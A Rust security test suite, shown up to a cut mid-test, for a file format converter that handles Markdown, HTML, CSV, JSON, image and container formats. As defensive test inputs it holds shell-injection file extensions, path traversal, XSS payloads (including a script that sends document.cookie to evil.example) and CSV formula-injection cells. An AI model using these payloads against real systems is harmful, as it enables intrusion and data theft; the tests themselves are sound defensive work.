#![forbid(unsafe_code)]
//! Comprehensive adversarial security and regression integration test suite for
//! [`file_normalizer::converter`].
//!
//! Covers:
//! 1. Format detection & extension spoofing defense.
//! 2. `Markdown <-> Html <-> PlainText` round-trips, 100% `<pre>`/`<code>` indentation
//!    preservation (tabs, leading spaces, nested blocks), and XSS/script/bidi/control-character
//!    sanitization.
//! 3. `Json <-> Csv` RFC 4180 escaping, formula-injection-like cells, deeply nested/malformed
//!    JSON, and ragged/malformed CSV rejection.
//! 4. `RawRgba <-> Ppm <-> Png` pixel fidelity (including multi-block stored zlib), malformed or
//!    truncated headers, zero-dimension rejection, and dimension/byte OOM caps.
//! 5. `PngFrameSequence (PFS1) <-> AviPng (RIFF/AVI MPNG)` round-trips and malformed/truncated
//!    container fuzzing.
//! 6. `Wav` PCM header validation, metadata extraction, and malformed/oversized chunk rejection.
//! 7. Monotonic taint preservation, mobile/tablet fail-closed denial, shell-free desktop fallback
//!    `argv` construction, and resource/size cap enforcement with zero-panic fuzzing.

use browser_core::{DeviceFormFactor, TrustLevel};
use file_normalizer::{
    BidirectionalFormatConverter, ConversionDirection, ConversionError, ConversionLimits,
    ConversionRequest, ConversionRoute, DeviceClass, MAX_CONVERSION_INPUT_BYTES,
    MAX_CONVERSION_OUTPUT_BYTES, MAX_CSV_COLUMNS, MAX_CSV_ROWS, MAX_EXTERNAL_FORMAT_LEN,
    MAX_IMAGE_DIMENSION, MAX_MEDIA_FRAMES, MAX_WAV_CHANNELS, MAX_WAV_SAMPLE_RATE,
    MIN_WAV_SAMPLE_RATE, MediaFormat, MediaMetadata, NormalizedBundle, WavHeader, decode_wav_pcm,
    encode_wav_pcm,
};

const PNG_SIGNATURE: [u8; 8] = [0x89, b'P', b'N', b'G', 0x0D, 0x0A, 0x1A, 0x0A];
const PFS_MAGIC: &[u8; 4] = b"PFS1";

/// Deterministic SplitMix64 PRNG for reproducible adversarial fuzzing without external deps.
struct SplitMix64 {
    state: u64,
}

impl SplitMix64 {
    const fn new(seed: u64) -> Self {
        Self { state: seed }
    }

    fn next_u64(&mut self) -> u64 {
        self.state = self.state.wrapping_add(0x9E37_79B9_7F4A_7C15);
        let mut z = self.state;
        z = (z ^ (z >> 30)).wrapping_mul(0xBF58_476D_1CE4_E5B9);
        z = (z ^ (z >> 27)).wrapping_mul(0x94D0_49BB_1331_11EB);
        z ^ (z >> 31)
    }

    fn gen_range(&mut self, upper: usize) -> usize {
        (self.next_u64() as usize) % upper
    }

    fn gen_bytes(&mut self, max_len: usize) -> Vec<u8> {
        let len = self.gen_range(max_len + 1);
        let mut out = Vec::with_capacity(len);
        for _ in 0..len {
            out.push((self.next_u64() & 0xFF) as u8);
        }
        out
    }
}

fn make_rgba_image(width: u32, height: u32, opaque: bool) -> Vec<u8> {
    let mut out = Vec::with_capacity((width as usize) * (height as usize) * 4);
    for y in 0..height {
        for x in 0..width {
            let r = ((x * 37 + y * 17) & 0xFF) as u8;
            let g = ((x * 13 + y * 53) & 0xFF) as u8;
            let b = ((x * 71 + y * 29) & 0xFF) as u8;
            let a = if opaque {
                255
            } else {
                ((x * 19 + y * 43 + 11) & 0xFF) as u8
            };
            out.extend_from_slice(&[r, g, b, a]);
        }
    }
    out
}

fn encode_test_png(
    converter: &BidirectionalFormatConverter,
    width: u32,
    height: u32,
    rgba: Vec<u8>,
) -> Vec<u8> {
    let mut req = ConversionRequest::new(MediaFormat::RawRgba, MediaFormat::Png, rgba);
    req.metadata.width = Some(width);
    req.metadata.height = Some(height);
    converter
        .convert(&req)
        .expect("valid RawRgba -> Png must succeed")
        .output_bytes
}

fn build_pfs1_container(
    width: u32,
    height: u32,
    fps: u16,
    frames: &[&[u8]],
    dedup_count: u32,
) -> Vec<u8> {
    let mut out = Vec::new();
    out.extend_from_slice(PFS_MAGIC);
    out.extend_from_slice(&1u16.to_le_bytes());
    out.extend_from_slice(&fps.to_le_bytes());
    out.extend_from_slice(&width.to_le_bytes());
    out.extend_from_slice(&height.to_le_bytes());
    out.extend_from_slice(&(frames.len() as u32).to_le_bytes());
    out.extend_from_slice(&dedup_count.to_le_bytes());

    let duration_ms = 1_000u64 / u64::from(fps.clamp(1, 60));
    for (idx, png) in frames.iter().enumerate() {
        out.extend_from_slice(&((idx as u64) * duration_ms).to_le_bytes());
        out.extend_from_slice(&duration_ms.to_le_bytes());
        out.extend_from_slice(&(0x1000u64 + idx as u64).to_le_bytes());
        out.extend_from_slice(&(0x2000u64 + idx as u64).to_le_bytes());
        out.extend_from_slice(&width.to_le_bytes());
        out.extend_from_slice(&height.to_le_bytes());
        out.extend_from_slice(&(idx as u32).to_le_bytes());
        out.extend_from_slice(&(png.len() as u32).to_le_bytes());
        out.extend_from_slice(png);
    }
    out
}

fn png_crc32(chunk_type: &[u8; 4], data: &[u8]) -> u32 {
    let mut crc = 0xFFFF_FFFFu32;
    for &byte in chunk_type.iter().chain(data.iter()) {
        crc ^= u32::from(byte);
        for _ in 0..8 {
            let mask = (crc & 1).wrapping_neg();
            crc = (crc >> 1) ^ (0xEDB8_8320 & mask);
        }
    }
    !crc
}

fn push_png_chunk(out: &mut Vec<u8>, chunk_type: &[u8; 4], data: &[u8]) {
    out.extend_from_slice(&(data.len() as u32).to_be_bytes());
    out.extend_from_slice(chunk_type);
    out.extend_from_slice(data);
    out.extend_from_slice(&png_crc32(chunk_type, data).to_be_bytes());
}

// ===========================================================================
// 1. Format Detection & Extension Spoofing Defense
// ===========================================================================

#[test]
fn format_detection_defeats_extension_spoofing_and_rejects_malicious_extensions() {
    let converter = BidirectionalFormatConverter::new();
    let png = encode_test_png(&converter, 2, 2, make_rgba_image(2, 2, true));

    // Magic bytes always beat spoofed extensions.
    assert_eq!(
        MediaFormat::detect(&png, Some("benign.txt")),
        Some(MediaFormat::Png)
    );
    assert_eq!(
        MediaFormat::detect(&png, Some("payload.html")),
        Some(MediaFormat::Png)
    );
    assert_eq!(
        MediaFormat::detect(b"%PDF-2.0\n%binary", Some("innocent.md")),
        Some(MediaFormat::ExternalMedia("pdf".to_owned()))
    );
    assert_eq!(
        MediaFormat::detect(b"\x00\x00\x00\x18ftypmp42", Some("readme.txt")),
        Some(MediaFormat::ExternalMedia("mp4".to_owned()))
    );
    assert_eq!(
        MediaFormat::detect(b"\x1A\x45\xDF\xA3\x01\x00matroska", Some("doc.csv")),
        Some(MediaFormat::ExternalMedia("mkv".to_owned()))
    );
    assert_eq!(
        MediaFormat::detect(b"\x1A\x45\xDF\xA3\x01\x00webm", Some("doc.csv")),
        Some(MediaFormat::ExternalMedia("webm".to_owned()))
    );
    assert_eq!(
        MediaFormat::detect(b"ID3\x03\x00\x00\x00", Some("image.png")),
        Some(MediaFormat::Mp3)
    );

    // Malicious extensions containing shell metacharacters or path traversal are rejected.
    for bad_ext in [
        "file.mp4;rm -rf /",
        "file.mp4|cat /etc/passwd",
        "file.$(whoami)",
        "file.`id`",
        "file.mp4&&echo pwned",
        "../../etc/passwd",
        "",
        "   ",
        ".",
    ] {
        assert_eq!(
            MediaFormat::from_extension(bad_ext),
            None,
            "malicious extension {bad_ext:?} must not resolve"
        );
    }

    // Overlong extension (> MAX_EXTERNAL_FORMAT_LEN) is rejected.
    let too_long = format!("file.{}", "a".repeat(MAX_EXTERNAL_FORMAT_LEN + 1));
    assert_eq!(MediaFormat::from_extension(&too_long), None);
}

// ===========================================================================
// 2. Markdown <-> Html <-> PlainText Round-Trips, Indentation & Sanitization
// ===========================================================================

#[test]
fn markdown_html_plaintext_preserves_tabs_spaces_and_nested_code_blocks() {
    let converter = BidirectionalFormatConverter::new();

    // Mix tabs, 2/4/8 leading spaces, blank lines inside code, and nested 3-backtick fence inside
    // a 4-backtick outer fence plus a tilde-fenced block.
    let markdown = concat!(
        "# Indentation Matrix\n\n",
        "````markdown\n",
        "```python\n",
        "def nested():\n",
        "    if True:\n",
        "\t\treturn \"tabbed\"\n",
        "        # 8 spaces\n",
        "```\n",
        "````\n\n",
        "~~~rust\n",
        "fn main() {\n",
        "\tlet x = 1;\n",
        "    if x > 0 {\n",
        "        println!(\"ok\");\n",
        "    }\n",
        "}\n",
        "~~~\n"
    );

    // Markdown -> Html
    let md_to_html = ConversionRequest::new(
        MediaFormat::Markdown,
        MediaFormat::Html,
        markdown.as_bytes().to_vec(),
    );
    let html_res = converter
        .convert(&md_to_html)
        .expect("Markdown -> Html must succeed");
    assert_eq!(html_res.route, ConversionRoute::PureRustInProcess);
    let html = String::from_utf8(html_res.output_bytes.clone()).expect("valid UTF-8");
    assert!(html.contains("<pre><code class=\"language-markdown\">"));
    assert!(html.contains("<pre><code class=\"language-rust\">"));
    assert!(
        html.contains("    if True:\n\t\treturn \"tabbed\"\n        # 8 spaces")
            || html.contains("    if True:\n\t\treturn &quot;tabbed&quot;\n        # 8 spaces")
    );
    assert!(
        html.contains("\tlet x = 1;\n    if x &gt; 0 {\n        println!(\"ok\");")
            || html.contains("\tlet x = 1;\n    if x &gt; 0 {\n        println!(&quot;ok&quot;);")
    );

    // Html -> Markdown (100% indentation preserved)
    let html_to_md = ConversionRequest::new(
        MediaFormat::Html,
        MediaFormat::Markdown,
        html_res.output_bytes.clone(),
    );
    let md_res = converter
        .convert(&html_to_md)
        .expect("Html -> Markdown must succeed");
    let round_md = String::from_utf8(md_res.output_bytes.clone()).expect("valid UTF-8");
    assert!(
        round_md.contains("    if True:\n\t\treturn \"tabbed\"\n        # 8 spaces"),
        "tabs and spaces must survive Html -> Markdown: {round_md}"
    );
    assert!(
        round_md.contains("\tlet x = 1;\n    if x > 0 {\n        println!(\"ok\");"),
        "rust block indentation must survive Html -> Markdown: {round_md}"
    );

    // Html -> PlainText (100% indentation preserved)
    let html_to_plain = ConversionRequest::new(
        MediaFormat::Html,
        MediaFormat::PlainText,
        html_res.output_bytes.clone(),
    );
    let plain_res = converter
        .convert(&html_to_plain)
        .expect("Html -> PlainText must succeed");
    let plain = String::from_utf8(plain_res.output_bytes).expect("valid UTF-8");
    assert!(plain.contains("    if True:\n\t\treturn \"tabbed\"\n        # 8 spaces"));
    assert!(plain.contains("\tlet x = 1;\n    if x > 0 {\n        println!(\"ok\");"));

    // PlainText -> Html preserves indented blocks inside <pre><code>
    let indented_plain =
        "Intro paragraph\n\n\tlevel_one:\n\t\tlevel_two:\n        eight_spaces()\n";
    let plain_to_html = ConversionRequest::new(
        MediaFormat::PlainText,
        MediaFormat::Html,
        indented_plain.as_bytes().to_vec(),
    );
    let p2h = converter
        .convert(&plain_to_html)
        .expect("PlainText -> Html must succeed");
    let p2h_str = String::from_utf8(p2h.output_bytes).expect("valid UTF-8");
    assert!(p2h_str.contains("<pre><code>\tlevel_one:\n\t\tlevel_two:\n        eight_spaces()"));

    // ConversionDirection::Reverse on Markdown <-> Html
    let mut rev_req = ConversionRequest::new(
        MediaFormat::Markdown,
        MediaFormat::Html,
        html_res.output_bytes,
    );
    rev_req.direction = ConversionDirection::Reverse;
    let rev_res = converter
        .convert(&rev_req)
        .expect("Reverse Html -> Markdown must succeed");
    assert_eq!(rev_res.source_format, MediaFormat::Html);
    assert_eq!(rev_res.target_format, MediaFormat::Markdown);
    let rev_md = String::from_utf8(rev_res.output_bytes).expect("valid UTF-8");
    assert!(rev_md.contains("\t\treturn \"tabbed\""));
}

#[test]
fn markdown_and_html_sanitize_xss_scripts_dangerous_urls_bidi_and_control_chars() {
    let converter = BidirectionalFormatConverter::new();

    // 1. Markdown -> Html: raw HTML tags, dangerous URL schemes, and malicious code-fence lang.
    let adversarial_md = concat!(
        "# <script>alert(1)</script> Title\n\n",
        "Click [evil1](javascript:alert(1)), ",
        "[evil2](JaVaScRiPt:alert(2)), ",
        "[evil3](vbscript:msgbox(1)), ",
        "[evil4](data:text/html,<script>alert(3)</script>), ",
        "[safe](https://example.org/ok?a=1&b=2).\n\n",
        "Inline `<img src=x onerror=alert(1)>` and **<svg onload=alert(1)>**.\n\n",
        "```rust\" onmouseover=\"alert(1)><script>x</script>\n",
        "    let s = \"<script>alert('code')</script>\";\n",
        "    // bidi RLO \u{202E}txt.exe\u{202C} and controls \u{0000}\u{0007}\u{001B}[31m\n",
        "```\n"
    );

    let req = ConversionRequest::new(
        MediaFormat::Markdown,
        MediaFormat::Html,
        adversarial_md.as_bytes().to_vec(),
    );
    let res = converter
        .convert(&req)
        .expect("adversarial Markdown -> Html must succeed safely");
    let html = String::from_utf8(res.output_bytes).expect("valid UTF-8");

    // Raw <script>, <img, <svg tags must never appear unescaped.
    assert!(!html.contains("<script>"), "unescaped <script> in {html}");
    assert!(!html.contains("<img "), "unescaped <img> in {html}");
    assert!(!html.contains("<svg "), "unescaped <svg> in {html}");
    assert!(
        !html.contains("onmouseover="),
        "attribute breakout via fence lang in {html}"
    );
    // Dangerous href schemes must be stripped (no <a href="javascript:..."> etc.).
    let lower_html = html.to_ascii_lowercase();
    assert!(!lower_html.contains("href=\"javascript:"));
    assert!(!lower_html.contains("href=\"vbscript:"));
    assert!(!lower_html.contains("href=\"data:"));
    // Safe https link and escaped entities must still work.
    assert!(
        html.contains("href=\"https://example.org/ok?a=1&amp;b=2\"") && html.contains(">safe</a>")
    );
    assert!(
        html.contains("&lt;script&gt;alert(&#") || html.contains("&lt;script&gt;alert('code')")
    );
    // Indentation inside the code block was still preserved.
    assert!(
        html.contains("    let s = \"&lt;script&gt;")
            || html.contains("    let s = &quot;&lt;script&gt;")
    );

    // 2. Html -> Markdown & Html -> PlainText strip <script> and <style> execution bodies.
    let adversarial_html = concat!(
        "<!DOCTYPE html><html><head>",
        "<style>body { background: url(javascript:alert(1)); }</style>",
        "<script>fetch('https://evil.example/steal?c=' + document.cookie)</script>",
        "</head><body>",
        "<h1>Safe Heading \u{202E}reversed\u{202C}\u{0007}</h1>",
        "<pre><code>    fn safe() {\n\t    let x = 1;\n    }</code></pre>",
        "<script>window.pwned = true;</script>",
        "</body></html>"
    );

    for target in [MediaFormat::Markdown, MediaFormat::PlainText] {
        let html_req = ConversionRequest::new(
            MediaFormat::Html,
            target.clone(),
            adversarial_html.as_bytes().to_vec(),
        );
        let out_res = converter
            .convert(&html_req)
            .expect("Html -> Markdown/PlainText must succeed");
        let text = String::from_utf8(out_res.output_bytes).expect("valid UTF-8");
        assert!(
            !text.contains("document.cookie"),
            "script content leaked into {target:?}: {text}"
        );
        assert!(
            !text.contains("window.pwned"),
            "body script leaked into {target:?}: {text}"
        );
        assert!(
            !text.contains("background: url"),
            "style content leaked into {target:?}: {text}"
        );
        assert!(
            text.contains("    fn safe() {\n\t    let x = 1;\n    }"),
            "code indentation lost in {target:?}: {text}"
        );
    }

    // 3. Invalid UTF-8 bytes must fail cleanly with InvalidUtf8 on text routes.
    let bad_utf8 = vec![0xFF, 0xFE, 0x80, 0x81];
    for (src, dst) in [
        (MediaFormat::PlainText, MediaFormat::Html),
        (MediaFormat::Markdown, MediaFormat::Html),
        (MediaFormat::Html, MediaFormat::Markdown),
        (MediaFormat::Csv, MediaFormat::Json),
    ] {
        let req = ConversionRequest::new(src, dst, bad_utf8.clone());
        assert!(matches!(
            converter.convert(&req),
            Err(ConversionError::InvalidUtf8(_))
        ));
    }
}

// ===========================================================================
// 3. Json <-> Csv RFC 4180 Escaping, Formula Cells, Malformed & Ragged Inputs
// ===========================================================================

#[test]
fn json_csv_rfc4180_unicode_crlf_and_formula_like_cells_round_trip() {
    let converter = BidirectionalFormatConverter::new();
    let original = serde_json::json!([
        {
            "cell_comma": "a,b,c",
            "cell_quote": "say \"hello\", \"world\"",
            "cell_crlf": "line1\r\nline2\nline3",
            "cell_unicode": "日本語 🚀 café Ω",
            "cell_formula_eq": "=CMD|' /C calc'!A0",
            "cell_formula_plus": "+1+1",
            "cell_formula_minus": "-2+3",
            "cell_formula_at": "@SUM(A1:A2)"
        },
        {
            "cell_comma": "",
            "cell_quote": "\"\"",
            "cell_crlf": "\r\n",
            "cell_unicode": "plain",
            "cell_formula_eq": "=HYPERLINK(\"http://evil.test\",\"click\")",
            "cell_formula_plus": "ok",
            "cell_formula_minus": "ok",
            "cell_formula_at": "ok"
        }
    ]);

    let to_csv = ConversionRequest::new(
        MediaFormat::Json,
        MediaFormat::Csv,
        serde_json::to_vec(&original).expect("serialize JSON"),
    );
    let csv_res = converter.convert(&to_csv).expect("Json -> Csv succeeds");
    let csv_text = String::from_utf8(csv_res.output_bytes.clone()).expect("valid UTF-8");
    // RFC 4180 escaping must quote fields containing commas, quotes, CR, or LF.
    assert!(csv_text.contains("\"a,b,c\""));
    assert!(csv_text.contains("\"say \"\"hello\"\", \"\"world\"\"\""));
    assert!(csv_text.contains("\"line1\r\nline2\nline3\""));
    assert!(csv_text.contains("日本語 🚀 café Ω"));
    assert!(csv_text.contains("\"=HYPERLINK(\"\"http://evil.test\"\",\"\"click\"\")\""));

    // Csv -> Json round-trips all fields identically.
    let to_json = ConversionRequest::new(MediaFormat::Csv, MediaFormat::Json, csv_res.output_bytes);
    let json_res = converter.convert(&to_json).expect("Csv -> Json succeeds");
    let round_tripped: serde_json::Value =
        serde_json::from_slice(&json_res.output_bytes).expect("valid JSON");
    assert_eq!(round_tripped, original);
}

#[test]
fn json_csv_handles_nested_json_empty_inputs_and_rejects_malformed_or_ragged_inputs() {
    let converter = BidirectionalFormatConverter::new();

    // Nested JSON objects/arrays/numbers/bools/nulls serialize deterministically to CSV cells.
    let nested = serde_json::json!([
        {"a": {"k": [1, 2, {"deep": true}]}, "b": null, "c": 42, "d": false},
        {"a": [1, 2, 3], "c": 99}
    ]);
    let nested_req = ConversionRequest::new(
        MediaFormat::Json,
        MediaFormat::Csv,
        serde_json::to_vec(&nested).expect("serialize"),
    );
    let nested_csv = converter
        .convert(&nested_req)
        .expect("nested JSON -> CSV succeeds");
    let csv_back =
        ConversionRequest::new(MediaFormat::Csv, MediaFormat::Json, nested_csv.output_bytes);
    let parsed: serde_json::Value = serde_json::from_slice(
        &converter
            .convert(&csv_back)
            .expect("CSV -> JSON succeeds")
            .output_bytes,
    )
    .expect("valid JSON");
    assert_eq!(parsed.as_array().map(Vec::len), Some(2));
    assert_eq!(parsed[0]["b"], serde_json::Value::String(String::new()));
    assert_eq!(parsed[0]["c"], serde_json::Value::String("42".to_owned()));
    assert_eq!(
        parsed[0]["d"],
        serde_json::Value::String("false".to_owned())
    );

    // Empty JSON array -> empty CSV -> empty JSON array.
    let empty_csv = converter
        .convert(&ConversionRequest::new(
            MediaFormat::Json,
            MediaFormat::Csv,
            b"[]".to_vec(),
        ))
        .expect("empty JSON array -> CSV");
    assert!(empty_csv.output_bytes.is_empty());
    let empty_json = converter
        .convert(&ConversionRequest::new(
            MediaFormat::Csv,
            MediaFormat::Json,
            Vec::new(),
        ))
        .expect("empty CSV -> JSON");
    assert_eq!(empty_json.output_bytes, b"[]");

    // Ragged CSV with fewer columns than header pads missing values with empty strings.
    let short_ragged = ConversionRequest::new(
        MediaFormat::Csv,
        MediaFormat::Json,
        b"col1,col2,col3\nonly_one\na,b\n".to_vec(),
    );
    let short_res = converter
        .convert(&short_ragged)
        .expect("short ragged CSV pads missing columns");
    let short_val: serde_json::Value =
        serde_json::from_slice(&short_res.output_bytes).expect("valid JSON");
    assert_eq!(short_val[0]["col1"], "only_one");
    assert_eq!(short_val[0]["col2"], "");
    assert_eq!(short_val[0]["col3"], "");

    // Ragged CSV with MORE columns than header must be rejected.
    let wide_ragged = ConversionRequest::new(
        MediaFormat::Csv,
        MediaFormat::Json,
        b"col1,col2\n1,2,3\n".to_vec(),
    );
    assert!(matches!(
        converter.convert(&wide_ragged),
        Err(ConversionError::MalformedInput(_))
    ));

    // Malformed CSV syntax variants must be rejected.
    for bad_csv in [
        "a,b\n\"unterminated,2",
        "a,b\n\"closed\"trailing,2",
        "a,b\nunquoted\"quote,2",
    ] {
        let req = ConversionRequest::new(
            MediaFormat::Csv,
            MediaFormat::Json,
            bad_csv.as_bytes().to_vec(),
        );
        assert!(
            matches!(
                converter.convert(&req),
                Err(ConversionError::MalformedInput(_))
            ),
            "malformed CSV {bad_csv:?} must fail"
        );
    }

    // Malformed / non-tabular JSON must be rejected for Json -> Csv.
    for bad_json in [
        b"{not valid json".as_slice(),
        b"{\"not\": \"an array\"}",
        b"[1, 2, 3]",
        b"[{\"ok\": 1}, \"not_an_object\"]",
    ] {
        let req = ConversionRequest::new(MediaFormat::Json, MediaFormat::Csv, bad_json.to_vec());
        assert!(
            matches!(
                converter.convert(&req),
                Err(ConversionError::MalformedInput(_))
            ),
            "non-tabular/malformed JSON must fail"
        );
    }

    // Tight CSV row and column limits must be enforced.
    let tight = BidirectionalFormatConverter::with_limits(ConversionLimits {
        max_csv_rows: 2,
        max_csv_columns: 2,
        ..ConversionLimits::default()
    });
    assert!(matches!(
        tight.convert(&ConversionRequest::new(
            MediaFormat::Csv,
            MediaFormat::Json,
            b"a,b,c\n1,2,3\n".to_vec(),
        )),
        Err(ConversionError::MalformedInput(_))
    ));
    assert!(matches!(
        tight.convert(&ConversionRequest::new(
            MediaFormat::Csv,
            MediaFormat::Json,
            b"a,b\n1,2\n3,4\n".to_vec(),
        )),
        Err(ConversionError::MalformedInput(_))
    ));
}

#[test]
fn sparse_json_and_csv_amplification_payloads_reject_without_oom() {
    let converter = BidirectionalFormatConverter::new();

    // 1. Sparse Json -> Csv near MAX_CSV_ROWS (100,000) x MAX_CSV_COLUMNS (1,024):
    //    First object declares 1,024 columns, remaining 99,999 objects are `{}`.
    //    Payload is ~315 KiB, while dense expansion would exceed 102M cells (>102 MiB).
    let mut sparse_json = String::with_capacity(400_000);
    sparse_json.push_str("[{");
    for col in 0..1_024 {
        if col > 0 {
            sparse_json.push(',');
        }
        sparse_json.push_str(&format!("\"c{col}\":\"\""));
    }
    sparse_json.push('}');
    for _ in 1..100_000 {
        sparse_json.push_str(",{}");
    }
    sparse_json.push(']');

    let json_req = ConversionRequest::new(
        MediaFormat::Json,
        MediaFormat::Csv,
        sparse_json.into_bytes(),
    );
    assert!(
        matches!(
            converter.convert(&json_req),
            Err(ConversionError::OutputTooLarge { actual, max })
                if actual > max && max == file_normalizer::MAX_CONVERSION_OUTPUT_BYTES
        ),
        "sparse 100k x 1024 Json -> Csv must reject with OutputTooLarge without OOM"
    );

    // 2. Sparse Csv -> Json near MAX_CSV_ROWS (100,000) x MAX_CSV_COLUMNS (1,024):
    //    1,024-column header + 99,999 short ragged rows (`x`).
    //    Payload is ~205 KiB, while dense JSON expansion would exceed 1 GiB.
    let mut sparse_csv = String::with_capacity(256_000);
    for col in 0..1_024 {
        if col > 0 {
            sparse_csv.push(',');
        }
        sparse_csv.push_str(&format!("c{col}"));
    }
    sparse_csv.push('\n');
    for _ in 1..100_000 {
        sparse_csv.push_str("x\n");
    }

    let csv_req =
        ConversionRequest::new(MediaFormat::Csv, MediaFormat::Json, sparse_csv.into_bytes());
    assert!(
        matches!(
            converter.convert(&csv_req),
            Err(ConversionError::OutputTooLarge { actual, max })
                if actual > max && max == file_normalizer::MAX_CONVERSION_OUTPUT_BYTES
        ),
        "sparse 100k x 1024 Csv -> Json must reject with OutputTooLarge without OOM"
    );

    // 3. Mid-stream BoundedWriter rejection for Json -> Csv where the O(1) lower bound passes
    //    (4 rows * 3 bytes = 12 <= 128), but cell values exceed max_output_bytes.
    let tight_output = BidirectionalFormatConverter::with_limits(ConversionLimits {
        max_output_bytes: 128,
        ..ConversionLimits::default()
    });
    let wide_cell = "A".repeat(80);
    let mid_stream_json = serde_json::json!([
        {"a": wide_cell, "b": "1"},
        {"a": wide_cell, "b": "2"},
        {"a": wide_cell, "b": "3"},
        {"a": wide_cell, "b": "4"}
    ]);
    let mid_stream_req = ConversionRequest::new(
        MediaFormat::Json,
        MediaFormat::Csv,
        serde_json::to_vec(&mid_stream_json).expect("serialize JSON"),
    );
    assert!(matches!(
        tight_output.convert(&mid_stream_req),
        Err(ConversionError::OutputTooLarge { actual, max: 128 }) if actual > 128
    ));
}

#[test]
fn csv_json_regression_duplicate_headers_empty_objects_ragged_rows_and_byte_parity() {
    let converter = BidirectionalFormatConverter::new();

    // 1. Empty JSON object arrays (`[{}]`, `[{}, {}]`) return empty CSV even with tiny max_output_bytes.
    let zero_out = BidirectionalFormatConverter::with_limits(ConversionLimits {
        max_output_bytes: 0,
        ..ConversionLimits::default()
    });
    for payload in [b"[]".as_slice(), b"[{}]".as_slice(), b"[{},{}]".as_slice()] {
        let res = zero_out
            .convert(&ConversionRequest::new(
                MediaFormat::Json,
                MediaFormat::Csv,
                payload.to_vec(),
            ))
            .expect("empty array or empty objects must return empty CSV");
        assert!(res.output_bytes.is_empty());
    }

    // 2. Duplicate CSV headers resolve to the last column value in sorted key order,
    //    including when a short ragged row omits the trailing duplicate column.
    let dup_csv = "z,a,z,m\nfirst_z,val_a,last_z,val_m\nonly_first_z,val_a2\n";
    let dup_res = converter
        .convert(&ConversionRequest::new(
            MediaFormat::Csv,
            MediaFormat::Json,
            dup_csv.as_bytes().to_vec(),
        ))
        .expect("duplicate CSV headers must convert cleanly");

    // Exact byte-for-byte parity with BTreeMap-backed serde_json::Map serialization.
    let expected_bytes =
        br#"[{"a":"val_a","m":"val_m","z":"last_z"},{"a":"val_a2","m":"","z":""}]"#;
    assert_eq!(
        dup_res.output_bytes.as_slice(),
        expected_bytes.as_slice(),
        "streamed Csv -> Json must match exact byte-for-byte sorted-key JSON output"
    );

    // 3. Header-only CSV returns empty JSON array `[]`.
    let header_only = converter
        .convert(&ConversionRequest::new(
            MediaFormat::Csv,
            MediaFormat::Json,
            b"col_b,col_a\n".to_vec(),
        ))
        .expect("header-only CSV returns empty JSON array");
    assert_eq!(header_only.output_bytes, b"[]");
}

// ===========================================================================
// 4. RawRgba <-> Ppm <-> Png Pixel Fidelity & Image Bomb Defenses
// ===========================================================================

#[test]
fn raw_rgba_ppm_png_pixel_fidelity_and_multi_block_zlib_round_trip() {
    let converter = BidirectionalFormatConverter::new();

    // 1. Alpha-channel fidelity across RawRgba -> Png -> RawRgba (200x100 = 80,100 scanline bytes,
    //    exercising multi-block RFC 1951 stored deflate blocks > 65,535 bytes).
    let (w, h) = (200u32, 100u32);
    let rgba_alpha = make_rgba_image(w, h, false);
    let png = encode_test_png(&converter, w, h, rgba_alpha.clone());
    assert!(png.starts_with(&PNG_SIGNATURE));

    let decoded_rgba = converter
        .convert(&ConversionRequest::new(
            MediaFormat::Png,
            MediaFormat::RawRgba,
            png.clone(),
        ))
        .expect("multi-block PNG -> RawRgba must succeed");
    assert_eq!(decoded_rgba.metadata.width, Some(w));
    assert_eq!(decoded_rgba.metadata.height, Some(h));
    assert_eq!(decoded_rgba.output_bytes, rgba_alpha);

    // 2. Opaque RGB fidelity across RawRgba -> Ppm -> Png -> Ppm -> RawRgba.
    let opaque_rgba = make_rgba_image(7, 5, true);
    let mut to_ppm =
        ConversionRequest::new(MediaFormat::RawRgba, MediaFormat::Ppm, opaque_rgba.clone());
    to_ppm.metadata.width = Some(7);
    to_ppm.metadata.height = Some(5);
    let ppm = converter.convert(&to_ppm).expect("RawRgba -> Ppm");
    let png_from_ppm = converter
        .convert(&ConversionRequest::new(
            MediaFormat::Ppm,
            MediaFormat::Png,
            ppm.output_bytes.clone(),
        ))
        .expect("Ppm -> Png");
    let ppm_from_png = converter
        .convert(&ConversionRequest::new(
            MediaFormat::Png,
            MediaFormat::Ppm,
            png_from_ppm.output_bytes,
        ))
        .expect("Png -> Ppm");
    assert_eq!(ppm_from_png.output_bytes, ppm.output_bytes);
    let back_rgba = converter
        .convert(&ConversionRequest::new(
            MediaFormat::Ppm,
            MediaFormat::RawRgba,
            ppm_from_png.output_bytes,
        ))
        .expect("Ppm -> RawRgba");
    assert_eq!(back_rgba.output_bytes, opaque_rgba);

    // 3. PPM comments in header are handled per Netpbm spec.
    let ppm_with_comment = b"P6\n# adversarial comment\n1 1\n# another comment\n255\n\x12\x34\x56";
    let decoded_comment = converter
        .convert(&ConversionRequest::new(
            MediaFormat::Ppm,
            MediaFormat::RawRgba,
            ppm_with_comment.to_vec(),
        ))
        .expect("PPM with comments must decode");
    assert_eq!(decoded_comment.output_bytes, vec![0x12, 0x34, 0x56, 0xFF]);
}

#[test]
fn image_malformed_headers_zero_dimensions_corrupted_crc_and_oom_caps() {
    let converter = BidirectionalFormatConverter::new();

    // Missing or zero RawRgba dimensions.
    for (w, h) in [
        (None, Some(2)),
        (Some(2), None),
        (Some(0), Some(2)),
        (Some(2), Some(0)),
    ] {
        let mut req = ConversionRequest::new(MediaFormat::RawRgba, MediaFormat::Png, vec![0; 16]);
        req.metadata.width = w;
        req.metadata.height = h;
        assert!(matches!(
            converter.convert(&req),
            Err(ConversionError::InvalidDimensions { .. })
        ));
    }

    // Mismatched RawRgba byte length.
    let mut bad_len = ConversionRequest::new(MediaFormat::RawRgba, MediaFormat::Ppm, vec![0; 12]);
    bad_len.metadata.width = Some(2);
    bad_len.metadata.height = Some(2);
    assert!(matches!(
        converter.convert(&bad_len),
        Err(ConversionError::MalformedInput(_))
    ));

    // Malformed / truncated / invalid-magic / invalid-maxval PPMs.
    let bad_ppms: &[&[u8]] = &[
        b"",
        b"P9\n1 1\n255\n\x00\x00\x00",   // invalid PNM magic
        b"P6\n1 1\n",                    // truncated header
        b"P6\n1 1\n65535\n\x00\x00\x00", // truncated 16-bit raster
        b"P6\n2 2\n255\n\x00\x00",       // truncated raster
    ];
    for ppm in bad_ppms {
        let req = ConversionRequest::new(MediaFormat::Ppm, MediaFormat::RawRgba, ppm.to_vec());
        assert!(
            matches!(
                converter.convert(&req),
                Err(ConversionError::MalformedInput(_))
            ),
            "malformed PPM must be rejected"
        );
    }

    // Zero-dimension and >MAX_IMAGE_DIMENSION PPMs must fail with InvalidDimensions.
    for ppm in [
